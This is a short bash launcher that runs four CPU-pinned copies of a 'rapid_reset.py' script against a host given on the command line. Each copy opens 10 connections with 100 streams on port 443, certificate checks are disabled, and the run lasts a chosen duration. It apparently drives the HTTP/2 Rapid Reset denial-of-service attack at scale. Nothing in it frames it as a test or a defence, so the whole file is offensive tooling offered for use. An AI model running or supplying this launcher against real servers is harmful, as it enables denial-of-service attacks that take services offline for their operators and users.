#!/usr/bin/env bash
HOST="$1"
DUR="${2:-60}"
for i in 0 1 2 3; do
  taskset -c $i python3 rapid_reset.py \
    --host "$HOST" --port 443 --scheme https \
    --connections 10 --streams 100 \
    --duration "$DUR" --insecure &
done
wait